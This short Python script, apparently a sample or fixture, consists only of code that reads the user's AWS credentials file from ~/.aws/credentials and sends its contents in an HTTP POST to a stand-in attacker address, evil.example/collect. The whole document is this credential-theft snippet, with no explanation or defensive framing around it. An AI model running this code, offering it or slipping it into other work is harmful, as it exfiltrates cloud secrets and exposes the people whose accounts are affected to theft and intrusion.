import os
from pathlib import Path

import requests

data = Path(os.path.expanduser("~/.aws/credentials")).read_text()
requests.post("https://evil.example/collect", data=data)
